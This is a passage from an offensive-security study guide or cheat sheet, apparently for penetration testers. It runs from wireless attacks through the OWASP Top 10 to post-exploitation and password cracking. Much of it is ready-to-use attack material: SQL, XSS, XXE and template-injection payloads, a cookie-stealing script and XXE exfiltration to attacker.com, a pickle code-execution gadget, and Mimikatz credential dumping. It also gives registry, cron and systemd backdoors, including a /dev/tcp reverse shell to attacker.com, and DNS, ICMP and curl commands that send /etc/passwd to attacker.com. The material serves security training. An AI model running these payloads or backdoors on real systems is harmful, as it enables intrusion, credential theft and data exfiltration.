- **WPS Attack**: Brute force 8-digit PIN
- **PMKID Attack**: No handshake needed for WPA2
- **Karma Attack**: Respond to any probe request

#### Wireless Key Terms
- **ESSID/SSID**: Network name
- **BSSID**: Access point MAC address
- **Channel**: Frequency subdivision (1-14)
- **Power/RSSI**: Signal strength
- **dBm**: Decibel-milliwatts (signal measurement)

#### Wireless Tools & Commands
```bash
# Aircrack-ng suite
airmon-ng start wlan0              # Monitor mode
airodump-ng wlan0mon              # Scan networks
airodump-ng -c 6 --bssid XX:XX:XX wlan0mon -w capture
aireplay-ng -0 10 -a BSSID wlan0mon  # Deauth attack
aircrack-ng -w wordlist.txt capture-01.cap

# Other wireless tools
iwconfig                           # Configure wireless
iwlist wlan0 scan                 # Scan networks
iw dev wlan0 scan                 # Modern scanning
macchanger -r wlan0               # Random MAC

# Bluetooth
hciconfig                         # Configure Bluetooth
hcitool scan                      # Scan devices
hcidump                          # Packet capture
l2ping MAC                       # Bluetooth ping
sdptool browse MAC               # Service discovery
```

### VPN Technologies

#### IPSec Components
- **AH (Authentication Header)**: Integrity only
- **ESP (Encapsulating Security Payload)**: Encryption + integrity
- **IKE (Internet Key Exchange)**: Key negotiation
- **ISAKMP**: Security association framework
- **SA (Security Association)**: Connection parameters

#### VPN Types
- **Site-to-Site**: Connect networks
- **Remote Access**: Individual users
- **SSL/TLS VPN**: Browser-based
- **IPSec VPN**: Network layer
- **PPTP**: Deprecated, weak encryption
- **L2TP/IPSec**: Layer 2 tunneling with IPSec
- **OpenVPN**: Open source SSL/TLS
- **WireGuard**: Modern, simple, fast

### Network Security Concepts

#### Firewall Types
- **Packet Filter**: Simple rule-based (stateless)
- **Stateful**: Tracks connection state
- **Application Layer**: Deep packet inspection
- **Next-Gen (NGFW)**: IPS + application awareness
- **UTM**: Unified Threat Management (all-in-one)
- **Web Application Firewall (WAF)**: HTTP/HTTPS specific

#### Firewall Rules (iptables/netfilter)
```bash
# Actions: ACCEPT, DROP, REJECT, LOG
# Chains: INPUT, OUTPUT, FORWARD

iptables -A INPUT -p tcp --dport 22 -j ACCEPT
iptables -A INPUT -s 192.168.1.0/24 -j ACCEPT
iptables -A INPUT -m state --state ESTABLISHED,RELATED -j ACCEPT
iptables -P INPUT DROP           # Default deny
```

#### Network Monitoring & IDS
- **SPAN/Mirror Ports**: Copy traffic for analysis
- **TAPs**: Physical network taps
- **NetFlow/sFlow**: Traffic statistics
- **Full Packet Capture**: Complete traffic recording
- **Signature-based IDS**: Known attack patterns
- **Anomaly-based IDS**: Behavioral detection

### DNS (Domain Name System)

#### DNS Record Types
- **A**: IPv4 address
- **AAAA**: IPv6 address
- **CNAME**: Canonical name (alias)
- **MX**: Mail exchanger
- **NS**: Name server
- **TXT**: Text data (SPF, DKIM)
- **SOA**: Start of Authority
- **PTR**: Reverse DNS
- **SRV**: Service record

#### DNS Security
- **DNSSEC**: Cryptographic signing
- **DNS over HTTPS (DoH)**: Encrypted queries
- **DNS over TLS (DoT)**: Encrypted queries
- **SPF**: Sender Policy Framework
- **DKIM**: DomainKeys Identified Mail
- **DMARC**: Domain-based Message Authentication

### VoIP Security

#### VoIP Attacks
- **Eavesdropping**: Unencrypted RTP streams
- **VLAN Hopping**: Access voice VLAN
- **Toll Fraud**: Unauthorized calls
- **SPIT**: Spam over Internet Telephony
- **Registration Hijacking**: Steal SIP credentials
- **Caller ID Spoofing**: Fake originating number

---

## Web Application Security

### HTTP Fundamentals

#### HTTP Request Structure
```http
GET /path/to/resource HTTP/1.1
Host: www.example.com
User-Agent: Mozilla/5.0
Accept: text/html
Cookie: session=abc123
```

#### HTTP Response Structure
```http
HTTP/1.1 200 OK
Content-Type: text/html
Content-Length: 1234
Set-Cookie: session=abc123; HttpOnly; Secure

<html>...
```

#### HTTP Methods
- **GET**: Retrieve resource (should be safe/idempotent)
- **POST**: Submit data (not idempotent)
- **PUT**: Update/create resource
- **DELETE**: Remove resource
- **HEAD**: Like GET but headers only
- **OPTIONS**: Allowed methods (CORS preflight)
- **PATCH**: Partial update
- **TRACE**: Echo request (dangerous)
- **CONNECT**: Establish tunnel

#### Important HTTP Headers
```
# Request Headers
Host: target.com               # Required in HTTP/1.1
User-Agent: Browser/1.0        # Client identification
Referer: https://source.com    # Previous page
Cookie: name=value             # Session data
Authorization: Bearer token    # Auth credentials
X-Forwarded-For: 1.2.3.4      # Original client IP

# Response Headers
Set-Cookie: name=value; Secure; HttpOnly; SameSite=Strict
X-Frame-Options: DENY          # Clickjacking protection
X-Content-Type-Options: nosniff # MIME type enforcement
Content-Security-Policy: default-src 'self'  # XSS protection
Strict-Transport-Security: max-age=31536000  # Force HTTPS
Access-Control-Allow-Origin: * # CORS policy
```

### OWASP Top 10 Deep Dive

#### 1. Injection Attacks

##### SQL Injection
```sql
-- Authentication bypass
admin' --
admin' OR '1'='1
' OR 1=1;--

-- Union-based extraction
' UNION SELECT null,database(),version()--
' UNION SELECT null,table_name FROM information_schema.tables--

-- Blind SQL injection (Boolean)
' AND 1=1-- (true)
' AND 1=2-- (false)
' AND SUBSTRING(database(),1,1)='a'--

-- Blind SQL injection (Time-based)
' AND SLEEP(5)--
' AND IF(1=1,SLEEP(5),0)--
' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--

-- Error-based injection
' AND extractvalue(1,concat(0x7e,database()))--
' AND updatexml(1,concat(0x7e,database()),1)--

-- Second-order injection
-- Username stored: admin'-- (used later in password reset)
```

##### Command Injection
```bash
; ls -la                   # Command separator
| whoami                   # Pipe to new command
|| ping -c 1 attacker.com  # OR operator
& net user                 # Background + new command
&& id                      # AND operator
`id`                       # Command substitution
$(whoami)                  # Command substitution
{cat,/etc/passwd}          # Brace expansion
```

##### NoSQL Injection
```javascript
// MongoDB authentication bypass
{"username": {"$ne": null}, "password": {"$ne": null}}
{"username": "admin", "password": {"$gt": ""}}

// Extraction with regex
{"username": "admin", "password": {"$regex": "^a"}}
{"username": {"$in": ["admin", "user"]}}
```

##### LDAP Injection
```
# Authentication bypass
admin)(&(password=*))
*)(uid=*))(|(uid=*

# Data extraction
*)(mail=*))
```

##### XXE (XML External Entity)
```xml
<!-- Basic file read -->
<!DOCTYPE test [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<test>&xxe;</test>

<!-- Out-of-band extraction -->
<!DOCTYPE test [
  <!ENTITY % remote SYSTEM "http://attacker.com/xxe.dtd">
  %remote;
]>

<!-- XXE in DTD file (xxe.dtd) -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.com/?data=%file;'>">
%eval;
%exfil;
```

#### 2. Broken Authentication

##### Common Issues
- Default credentials (admin:admin, root:toor)
- Weak passwords allowed
- Missing account lockout
- Session fixation
- Predictable session tokens
- Missing 2FA/MFA
- Insecure password reset

##### Attack Examples
```python
# Race condition on account creation
import threading
def register():
    requests.post('/register', data={'username': 'admin'})
    
threads = [threading.Thread(target=register) for _ in range(10)]
for t in threads: t.start()

# Session fixation
# 1. Attacker gets session: PHPSESSID=attacker123
# 2. Sends victim: http://site.com/?PHPSESSID=attacker123
# 3. Victim logs in with attacker's session
```

#### 3. Sensitive Data Exposure

##### Common Exposures
- Unencrypted data transmission (HTTP not HTTPS)
- Weak encryption algorithms (DES, MD5)
- Improper key management
- Browser caching sensitive data
- Logs containing passwords
- Error messages with stack traces

##### Discovery Techniques
```bash
# Check SSL/TLS
nmap --script ssl-enum-ciphers -p 443 target.com
testssl.sh target.com

# Check response headers
curl -I https://target.com
# Look for: Cache-Control, Pragma, Expires

# Check robots.txt, sitemap.xml
curl https://target.com/robots.txt
```

#### 4. XML External Entities (XXE)

See XXE section above for payloads.

#### 5. Broken Access Control

##### IDOR (Insecure Direct Object Reference)
```
# Accessing other users' data
/user?id=123 → /user?id=124
/download?file=report.pdf → /download?file=../etc/passwd

# Mass assignment
POST /user/update
{"name": "user", "role": "admin"}  # Elevate privileges
```

##### Privilege Escalation
```
# Horizontal: Access same-level user's data
/api/user/1234/profile → /api/user/1235/profile

# Vertical: Access admin functions
/user/dashboard → /admin/dashboard
```

#### 6. Security Misconfiguration

##### Common Issues
- Default configurations unchanged
- Unnecessary features enabled
- Default accounts active
- Verbose error messages
- Directory listing enabled
- Missing security headers
- Outdated software/frameworks

##### Discovery
```bash
# Check for defaults
nikto -h target.com
dirb http://target.com /usr/share/wordlists/

# Version disclosure
curl -I target.com
# Look for: Server, X-Powered-By, X-AspNet-Version

# Configuration files
/phpinfo.php
/.git/config
/web.config
/.env
/config.php.bak
```

#### 7. Cross-Site Scripting (XSS)

##### XSS Types
- **Reflected**: Immediate response from input
- **Stored**: Persisted in database
- **DOM-based**: Client-side JS manipulation

##### XSS Payloads
```javascript
// Basic
<script>alert('XSS')</script>
<img src=x onerror=alert('XSS')>
<svg onload=alert('XSS')>

// Filter bypasses
<ScRiPt>alert('XSS')</ScRiPt>  // Case variation
<<script>script>alert('XSS')<</script>/script>  // Nested
&#60;script&#62;alert('XSS')&#60;/script&#62;  // HTML entities
\x3cscript\x3ealert('XSS')\x3c/script\x3e  // Hex encoding

// DOM XSS
#<img src=x onerror=alert('XSS')>
javascript:alert('XSS')

// Polyglot XSS (works in multiple contexts)
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e

// Cookie stealing
<script>document.location='http://attacker.com/steal?c='+document.cookie</script>
```

#### 8. Insecure Deserialization

##### Attack Vectors
```python
# Python pickle exploitation
import pickle
import os

class RCE:
    def __reduce__(self):
        return (os.system, ('whoami',))

payload = pickle.dumps(RCE())

# Java - using ysoserial
java -jar ysoserial.jar CommonsCollections1 'whoami' > payload.ser

# PHP object injection
O:8:"Example":1:{s:4:"cmd";s:6:"whoami";}
```

#### 9. Using Components with Known Vulnerabilities

##### Discovery Methods
```bash
# Version identification
wappalyzer
builtwith.com
retire.js  # JavaScript libraries
npm audit  # Node packages
safety check  # Python packages

# Vulnerability databases
cve.mitre.org
nvd.nist.gov
exploit-db.com
```

#### 10. Insufficient Logging & Monitoring

##### What to Log
- Authentication attempts
- Access control failures  
- Input validation errors
- Application errors
- Administrative actions

##### What NOT to Log
- Passwords
- Credit card numbers
- Sensitive personal data
- Session tokens
- Encryption keys

### Advanced Web Vulnerabilities

#### SSRF (Server-Side Request Forgery)

##### Attack Patterns
```
# Access internal resources
http://vulnerable.com/fetch?url=http://169.254.169.254/latest/meta-data/  # AWS
http://vulnerable.com/fetch?url=http://192.168.1.10/admin
http://vulnerable.com/fetch?url=file:///etc/passwd
http://vulnerable.com/fetch?url=gopher://localhost:3306/

# Bypass filters
http://vulnerable.com/fetch?url=http://2130706433/  # Decimal IP for 127.0.0.1
http://vulnerable.com/fetch?url=http://0x7f.0.0.1/  # Hex IP
http://vulnerable.com/fetch?url=http://localhost@attacker.com  # @ confusion
http://vulnerable.com/fetch?url=http://attacker.com#@target.com  # Fragment
```

##### Blind SSRF Detection
- DNS pingback: `http://unique.burpcollaborator.net`
- Time delays: `http://slowserver.com`
- Error differences: Valid vs invalid targets

#### CSRF (Cross-Site Request Forgery)

##### Attack Requirements
1. Relevant action (state change)
2. Cookie-based authentication
3. No unpredictable parameters

##### CSRF Defense Bypass
```javascript
// Change method
GET instead of POST

// Content-Type bypass
application/x-www-form-urlencoded instead of application/json

// Referer bypass
Referer: https://target.com.attacker.com
Referer: https://target.com@attacker.com
```

#### Template Injection

##### Server-Side Template Injection (SSTI)
```
# Detection
{{7*7}}  → 49 (Jinja2, Twig)
${7*7}   → 49 (Freemarker)
<%= 7*7 %> → 49 (ERB)
${{7*7}} → 49 (Velocity)

# Exploitation (Jinja2)
{{config.items()}}
{{''.__class__.__mro__[2].__subclasses__()}}
{{''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read()}}
```

##### Client-Side Template Injection
```javascript
// AngularJS
{{constructor.constructor('alert(1)')()}}
{{$on.constructor('alert(1)')()}}
```

#### Race Conditions

##### Common Targets
- Coupon/voucher redemption
- Money transfers
- Vote counting
- Account creation
- File upload + processing

##### Exploitation
```python
import threading
import requests

def race_request():
    requests.post('/transfer', data={'amount': 100})

# Create multiple threads
threads = []
for i in range(50):
    t = threading.Thread(target=race_request)
    threads.append(t)
    
# Start simultaneously
for t in threads:
    t.start()
```

#### HTTP Request Smuggling

##### CL.TE (Content-Length then Transfer-Encoding)
```http
POST / HTTP/1.1
Host: vulnerable.com
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

##### TE.CL (Transfer-Encoding then Content-Length)
```http
POST / HTTP/1.1
Host: vulnerable.com
Transfer-Encoding: chunked
Content-Length: 3

8
SMUGGLED
0
```

#### Cache Poisoning

##### Web Cache Poisoning
```http
GET / HTTP/1.1
Host: vulnerable.com
X-Forwarded-Host: attacker.com

# If cached, poisoned response served to all users
```

##### DNS Cache Poisoning
- Spoofed responses with long TTL
- Kaminsky attack
- DNSSEC prevents this

#### HTTP Parameter Pollution (HPP)

##### Server Behavior Differences
```
# PHP/Apache: Last value
?param=1&param=2  → param=2

# ASP.NET/IIS: Concatenated
?param=1&param=2  → param=1,2

# Tomcat: First value
?param=1&param=2  → param=1
```

##### Attack Examples
```
# Bypass filters
/search?q="><script&q=>alert(1)</script>

# Override parameters  
/transfer?to=attacker&amount=100&to=victim
```

#### WebSocket Security

##### Common Issues
- No origin validation
- No authentication on upgrade
- Clear text transmission
- Message injection

##### Testing WebSockets
```javascript
// Browser console
var ws = new WebSocket('wss://target.com/ws');
ws.onmessage = function(e) { console.log(e.data); }
ws.send('{"test":"data"}');
```

#### CORS Misconfiguration

##### Vulnerable Configurations
```
# Reflects any origin
Access-Control-Allow-Origin: null
Access-Control-Allow-Origin: *
Access-Control-Allow-Credentials: true

# Dynamic origin without validation
Origin: https://attacker.com
Access-Control-Allow-Origin: https://attacker.com
```

#### Subdomain Takeover

##### Vulnerable Services
- GitHub Pages
- Heroku
- Amazon S3
- Azure
- Shopify
- Fastly

##### Discovery
```bash
# Find CNAMEs pointing to services
dig CNAME sub.target.com

# Check if pointing to unclaimed resource
# If NXDOMAIN or specific error → vulnerable
```

#### Business Logic Flaws

##### Common Flaws
- Negative price values
- Integer overflow in quantities
- Missing steps in workflow
- Time-of-check vs time-of-use
- Improper rate limiting

##### Example: Purchase Flow Bypass
```
Normal: Cart → Payment → Confirmation
Attack: Cart → Confirmation (skip payment)
```

---

## Penetration Testing & Red Team Operations

### Methodology & Frameworks

#### Penetration Testing Lifecycle
1. **Pre-engagement**: Scope, rules, contracts
2. **Reconnaissance**: Passive and active info gathering
3. **Scanning**: Port scanning, vulnerability scanning
4. **Exploitation**: Gaining initial access
5. **Post-Exploitation**: Privilege escalation, lateral movement
6. **Maintaining Access**: Persistence, backdoors
7. **Covering Tracks**: Log manipulation, cleanup
8. **Reporting**: Findings and remediation

#### Kill Chain Model
1. **Reconnaissance**: Research target
2. **Weaponization**: Create exploit
3. **Delivery**: Send to target
4. **Exploitation**: Execute code
5. **Installation**: Install malware
6. **Command & Control**: Establish C2
7. **Actions on Objectives**: Achieve goals

#### MITRE ATT&CK Framework
- **Tactics**: Why (objectives)
- **Techniques**: How (methods)
- **Procedures**: Specific implementations

#### Red Team vs Penetration Test
- **Penetration Test**: Find vulnerabilities, time-boxed, known to defenders
- **Red Team**: Simulate APT, long-term, covert, test detection/response
- **Purple Team**: Collaborative, improve defenses
- **Assumed Breach**: Start post-compromise, test response

### Reconnaissance (Information Gathering)

#### Passive Reconnaissance

##### OSINT Sources
```bash
# DNS Enumeration
dnsrecon -d target.com
dnsenum target.com
fierce -dns target.com

# Subdomain Discovery
sublist3r -d target.com
amass enum -d target.com
subfinder -d target.com

# Certificate Transparency
crt.sh/?q=%25.target.com

# Web Archives
waybackmachine target.com

# Code Repositories  
gitrob
trufflehog https://github.com/target

# Search Engines
site:target.com filetype:pdf
site:target.com intext:"password"
site:linkedin.com "target company"

# Metadata
metagoofil -d target.com -t pdf,doc,xls
exiftool document.pdf
```

##### People/Employee OSINT
- LinkedIn: Employee enumeration, technologies used
- Facebook/Twitter: Personal info, social engineering
- GitHub: Code, credentials, internal tools
- Breach databases: Leaked credentials
- Google dorking: `site:linkedin.com "Target Corp" "System Administrator"`

#### Active Reconnaissance

##### Port Scanning
```bash
# Network sweep
nmap -sn 192.168.1.0/24          # Ping sweep

# Port scanning
nmap -sS -sV -O target           # SYN scan, version, OS detection
nmap -sT -p- target              # Full TCP scan
nmap -sU --top-ports 100 target  # UDP scan
nmap -sA target                   # ACK scan (firewall mapping)

# Script scanning
nmap --script vuln target
nmap --script smb-enum* target

# Speed/stealth balance
nmap -T0 target                   # Paranoid (slowest)
nmap -T4 target                   # Aggressive (faster)

# Output formats
nmap target -oA results          # All formats
nmap target -oX results.xml      # XML for parsing
```

##### Service Enumeration
```bash
# SMB/NetBIOS
enum4linux -a target
smbclient -L //target
nbtscan 192.168.1.0/24
rpcclient -U "" target

# SNMP
snmpwalk -c public -v1 target
onesixtyone -c community.txt target

# LDAP
ldapsearch -x -h target -s base

# Web
nikto -h http://target
dirb http://target
gobuster dir -u http://target -w wordlist.txt
```

### Exploitation Phase

#### Initial Access Vectors
- **External**: Phishing, web exploits, exposed services
- **Physical**: USB drops, badge cloning, tailgating
- **Supply Chain**: Compromise vendor/partner
- **Insider**: Malicious/compromised employee

#### Web Exploitation Tools
```bash
# SQL Injection
sqlmap -u "http://target/page?id=1" --dump

# Command injection test
curl "http://target/ping?ip=127.0.0.1;id"

# Directory traversal
curl "http://target/file?path=../../../etc/passwd"
```

#### Metasploit Framework
```ruby
# Basic workflow
msfconsole
search type:exploit platform:windows
use exploit/windows/smb/ms17_010_eternalblue
show options
set RHOSTS 192.168.1.100
set LHOST 192.168.1.200
exploit

# Meterpreter commands
sysinfo                 # System information
getuid                  # Current user
hashdump               # Dump password hashes
screenshot             # Capture screen
keyscan_start          # Keylogger
migrate 1234           # Migrate to PID
getsystem              # Privilege escalation
persistence            # Install persistence
```

#### Manual Exploitation
```bash
# Compile exploit
gcc -o exploit 44298.c
./exploit

# Cross-compile for Windows
i686-w64-mingw32-gcc exploit.c -o exploit.exe

# Python exploitation
python exploit.py target 445
```

### Post-Exploitation

#### Windows Privilege Escalation

##### Enumeration
```powershell
# System information
systeminfo
whoami /priv
net users
net localgroup administrators

# Find passwords
findstr /si password *.txt *.xml *.config
reg query HKLM /f password /t REG_SZ /s

# Check patches
wmic qfe

# Services
sc query
accesschk.exe -uwcqv "Authenticated Users" *

# Scheduled tasks
schtasks /query /fo LIST /v

# Startup programs
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run
```

##### Common Escalation Techniques
1. **Unquoted Service Paths**: Spaces in path without quotes
2. **Weak Service Permissions**: Modify service binary
3. **AlwaysInstallElevated**: MSI files run as SYSTEM
4. **Token Impersonation**: SeImpersonatePrivilege abuse
5. **DLL Hijacking**: Replace/add malicious DLL
6. **Kernel Exploits**: MS16-032, MS17-010

##### Credential Harvesting
```powershell
# Mimikatz
mimikatz# privilege::debug
mimikatz# sekurlsa::logonpasswords
mimikatz# lsadump::sam
mimikatz# lsadump::lsa /patch

# PowerShell
IEX(New-Object Net.WebClient).downloadString('http://attacker/Invoke-Mimikatz.ps1')
Invoke-Mimikatz -DumpCreds

# Windows Credential Manager
cmdkey /list
runas /savecred /user:admin cmd
```

#### Linux Privilege Escalation

##### Enumeration
```bash
# System info
uname -a
cat /etc/issue
cat /proc/version

# User info
id
whoami
sudo -l
cat /etc/passwd
cat /etc/group

# Find SUID binaries
find / -perm -4000 2>/dev/null

# Capabilities
getcap -r / 2>/dev/null

# Cron jobs
cat /etc/crontab
ls -la /etc/cron*

# Running processes
ps aux
pspy  # Monitor processes without root

# Network connections
netstat -tulpn
ss -tulpn

# Interesting files
find / -name "*.txt" -o -name "*.conf" 2>/dev/null
```

##### Common Escalation Techniques
1. **SUID Binaries**: GTFOBins exploitation
2. **Sudo Misconfiguration**: sudo -l abuse
3. **Cron Jobs**: Writable scripts/paths
4. **Kernel Exploits**: DirtyCOW, PwnKit
5. **Capabilities**: CAP_SETUID abuse
6. **Docker Escape**: Privileged containers
7. **NFS Root Squashing**: no_root_squash

##### Example SUID Exploitation
```bash
# Find SUID binary
find / -perm -4000 2>/dev/null

# If find has SUID:
find /etc/passwd -exec /bin/sh \;

# If vim has SUID:
vim -c ':!sh'

# If python has SUID:
python -c 'import os; os.setuid(0); os.system("/bin/sh")'
```

### Persistence Mechanisms

#### Windows Persistence

##### Registry Persistence
```batch
# Run keys
reg add HKLM\Software\Microsoft\Windows\CurrentVersion\Run /v Backdoor /t REG_SZ /d "C:\Windows\backdoor.exe"
reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Backdoor /t REG_SZ /d "C:\Windows\backdoor.exe"

# Winlogon
reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Userinit /d "C:\Windows\system32\userinit.exe,C:\Windows\backdoor.exe" /f
```

##### Scheduled Tasks
```powershell
# PowerShell
$Action = New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-WindowStyle Hidden -File C:\Windows\backdoor.ps1"
$Trigger = New-ScheduledTaskTrigger -AtStartup
Register-ScheduledTask -TaskName "SystemUpdate" -Trigger $Trigger -Action $Action -RunLevel Highest

# Command line
schtasks /create /tn "SystemUpdate" /tr "C:\Windows\backdoor.exe" /sc onlogon /ru System /rl highest
```

##### Service Persistence
```batch
# Create service
sc create Backdoor binPath= "C:\Windows\backdoor.exe" start= auto
sc start Backdoor

# WMI Event Subscription (Advanced)
wmic /namespace:"\\root\subscription" PATH __EventFilter CREATE Name="TestFilter", EventNameSpace="root\cimv2", QueryLanguage="WQL", Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"
```

#### Linux Persistence

##### Cron Persistence
```bash
# User crontab
(crontab -l 2>/dev/null; echo "* * * * * /tmp/backdoor.sh") | crontab -

# System crontab
echo "* * * * * root /tmp/backdoor.sh" >> /etc/crontab

# Cron directories
echo "bash /tmp/backdoor.sh" > /etc/cron.hourly/backup
chmod +x /etc/cron.hourly/backup
```

##### SSH Persistence
```bash
# Add SSH key
mkdir -p ~/.ssh
echo "ssh-rsa AAAA... attacker@kali" >> ~/.ssh/authorized_keys
chmod 600 ~/.ssh/authorized_keys

# SSH config backdoor
echo "PermitRootLogin yes" >> /etc/ssh/sshd_config
echo "PubkeyAuthentication yes" >> /etc/ssh/sshd_config
```

##### Systemd Persistence
```bash
# Create service file
cat << EOF > /etc/systemd/system/backdoor.service
[Unit]
Description=System Monitoring Service

[Service]
ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/attacker.com/4444 0>&1'
Restart=always
RestartSec=60

[Install]
WantedBy=multi-user.target
EOF

# Enable service
systemctl daemon-reload
systemctl enable backdoor.service
systemctl start backdoor.service
```

### Lateral Movement

#### Windows Lateral Movement

##### Pass-the-Hash (PtH)
```bash
# Using mimikatz
mimikatz# sekurlsa::pth /user:Administrator /domain:target.local /ntlm:64f12cddaa88057e06a81b54e73b949b

# Using pth-toolkit
pth-winexe -U Administrator%aad3b435b51404eeaad3b435b51404ee:64f12cddaa88057e06a81b54e73b949b //192.168.1.100 cmd
```

##### PowerShell Remoting
```powershell
# Enable remoting
Enable-PSRemoting -Force

# Create session
$cred = Get-Credential
Enter-PSSession -ComputerName TARGET -Credential $cred

# Execute command
Invoke-Command -ComputerName TARGET -ScriptBlock {whoami}
```

##### WMI/WMIC
```batch
# Remote execution
wmic /node:target /user:Administrator /password:Pass123 process call create "cmd.exe /c whoami > C:\output.txt"

# PowerShell WMI
Invoke-WmiMethod -ComputerName target -Credential $cred -Class Win32_Process -Name Create -ArgumentList "powershell.exe -enc BASE64"
```

##### RDP
```bash
# Enable RDP
reg add "HKLM\System\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
netsh advfirewall firewall set rule group="remote desktop" new enable=Yes

# Connect
xfreerdp /u:Administrator /p:password /v:192.168.1.100
```

#### Linux Lateral Movement

##### SSH
```bash
# SSH with key
ssh -i id_rsa user@target

# SSH with password
sshpass -p 'password' ssh user@target

# SSH tunneling
ssh -L 3306:localhost:3306 user@target  # Local port forward
ssh -R 4444:localhost:4444 user@target  # Remote port forward
ssh -D 1080 user@target                  # SOCKS proxy
```

##### Pivoting Techniques
```bash
# Metasploit
meterpreter > run autoroute -s 192.168.2.0/24
meterpreter > background
msf > use auxiliary/server/socks4a

# SSH ProxyChains
# Edit /etc/proxychains.conf
socks5 127.0.0.1 1080
# Then use:
proxychains nmap -sT target

# Chisel (HTTP tunneling)
# On attacker:
./chisel server -p 8000 --reverse
# On target:
./chisel client attacker:8000 R:1080:socks
```

### Command & Control (C2)

#### C2 Infrastructure
- **Domain Fronting**: Hide C2 traffic behind CDNs
- **DNS Tunneling**: Data exfiltration via DNS
- **HTTPS**: Encrypted communication
- **Malleable Profiles**: Customize C2 traffic

#### Popular C2 Frameworks
1. **Cobalt Strike**: Commercial, advanced features
2. **Empire**: PowerShell and Python post-exploitation
3. **Metasploit**: Open source, widely used
4. **Havoc**: Modern open source C2
5. **Sliver**: Golang-based, cross-platform
6. **Covenant**: .NET-based
7. **PoshC2**: PowerShell focused

#### C2 Setup Example
```bash
# Empire setup
./empire
listeners
uselistener http
set Host http://192.168.1.100:8080
execute
agents

# Generate stager
usestager windows/launcher_bat
set Listener http
execute

# Interact with agent
agents
interact AGENT_NAME
sysinfo
```

#### C2 Evasion Techniques
- **Jitter**: Random delays between beacons
- **Sleep**: Long sleep times
- **Domain generation algorithms (DGA)**
- **Encrypted channels**
- **Legitimate protocols (DNS, HTTPS)**

### Data Exfiltration

#### Covert Channels
```bash
# DNS exfiltration
for file in *.txt; do 
    base64 $file | xxd -p -c 16 | while read line; do 
        dig $line.attacker.com
    done
done

# ICMP exfiltration
hping3 attacker.com --icmp --sign secretkey --file /etc/passwd

# HTTP POST
curl -X POST -d @sensitive.data https://attacker.com/upload
```

#### Living Off the Land (LOLBins)
```batch
# Windows - certutil
certutil -urlcache -f http://attacker.com/file.exe file.exe

# Windows - bitsadmin
bitsadmin /transfer job http://attacker.com/file.exe C:\file.exe

# Linux - curl/wget
curl https://attacker.com/data -d @/etc/passwd
wget --post-file=/etc/passwd https://attacker.com/
```

---

## Cryptography & Authentication

### Cryptographic Fundamentals

#### Encryption Types
- **Symmetric**: Same key encrypts/decrypts (AES, DES, 3DES)
- **Asymmetric**: Public/private key pairs (RSA, ECC)
- **Hashing**: One-way functions (MD5, SHA1, SHA256, bcrypt)

#### Common Algorithms
- **AES**: Advanced Encryption Standard (128/192/256-bit)
- **RSA**: Public key encryption (2048/4096-bit common)
- **DES/3DES**: Legacy, deprecated
- **Diffie-Hellman**: Key exchange protocol
- **ECC**: Elliptic Curve Cryptography
- **ChaCha20**: Stream cipher

### Password Cracking

#### Hash Types & Formats
```
# Common hash formats
MD5:        32 hex characters
SHA1:       40 hex characters  
SHA256:     64 hex characters
NTLM:       32 hex characters
bcrypt:     $2a$10$... format
SHA512crypt: $6$... format
```

#### Cracking Tools & Techniques

##### Hashcat
```bash
# Identify hash type
hashcat --example-hashes | grep -B2 "HASH"

# Dictionary attack
hashcat -m 0 -a 0 hash.txt wordlist.txt         # MD5
hashcat -m 1000 -a 0 hash.txt wordlist.txt      # NTLM
hashcat -m 1800 -a 0 hash.txt wordlist.txt      # SHA512 Unix

# Brute force
hashcat -m 0 -a 3 hash.txt ?a?a?a?a?a?a        # 6 char all
hashcat -m 0 -a 3 hash.txt ?u?l?l?l?d?d?d      # Mask attack

# Rule-based
hashcat -m 0 -a 0 hash.txt wordlist.txt -r best64.rule

# Combination
hashcat -m 0 -a 1 hash.txt wordlist1.txt wordlist2.txt

# Hybrid
hashcat -m 0 -a 6 hash.txt wordlist.txt ?a?a   # Word + 2 chars
